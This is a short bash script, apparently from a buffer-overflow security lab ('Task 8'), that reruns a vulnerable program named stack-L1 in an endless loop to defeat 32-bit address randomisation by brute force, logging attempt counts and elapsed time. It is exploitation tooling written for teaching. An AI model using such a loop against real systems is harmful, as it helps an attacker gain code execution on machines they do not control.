#!/bin/bash
# brute_force_aslr.sh - Task 8: Defeating 32-bit ASLR by brute force

SECONDS=0
COUNT=0

echo "[*] Launching ASLR brute force attack on stack-L1..."

while true; do
    ((COUNT++))
    min=$((SECONDS / 60))
    sec=$((SECONDS % 60))

    if (( COUNT % 1000 == 0 )); then
        echo "[$min min $sec sec] Attempts: $COUNT"
    fi

    ./stack-L1
done
